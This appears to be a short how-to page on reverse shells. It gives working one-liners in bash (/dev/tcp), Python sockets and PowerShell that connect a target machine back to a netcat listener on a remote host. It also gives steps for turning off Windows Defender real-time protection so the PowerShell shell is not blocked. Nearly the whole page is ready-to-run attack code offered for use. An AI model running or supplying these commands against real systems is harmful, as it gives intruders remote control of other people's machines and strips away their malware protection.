# Overview
Reverse shells are a useful way to create remote shell access to a target device when other methods such as a php shell or ssh aren't available to you. You must initiate the shell from your target machine and then listen for it with a utility like netcat on your host machine. It's important to note that a reverse shell is completely transparent to anyone observing your traffic.

# Methods
## Native Bash
From the client or host machine, start a netcat listener on your preferred port.
```
nc -l -p 4449
```

Then, from your target machine initiate the shell with the following:
```
/bin/bash -i >& /dev/tcp/10.0.17.35/4449 0>&1
```
Make sure to specify the ip address of your client machine, in my case 10.0.17.35.

## Python
If for some reason you don't want to use the built-in bash utility [this](https://medium.com/geekculture/breaking-down-a-python-reverse-shell-one-liner-752041733e5f) is a good alternative. The setup is the same with your netcat listener set up on the client. On the host run:
```
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

## Powershell
Initiating a reverse shell from Powershell is a bit more difficult as Windows Defender will block your attempt to *use your own computer the way you want* by default. To defeat it go to Windows Security> Virus and Threat Protection> Manage Virus and Threat Protection Settings and turn off Real-time protection. \
<img width="981" height="775" alt="image" src="https://github.com/user-attachments/assets/ab0cbc59-c993-4942-b16f-66f5516c1d14" /> \
After this you can initiate the connection on the target machine with:
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535\|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 \| Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
<img width="1211" height="631" alt="image" src="https://github.com/user-attachments/assets/708531fc-05ac-4865-a56d-0a56ac5ffcb8" />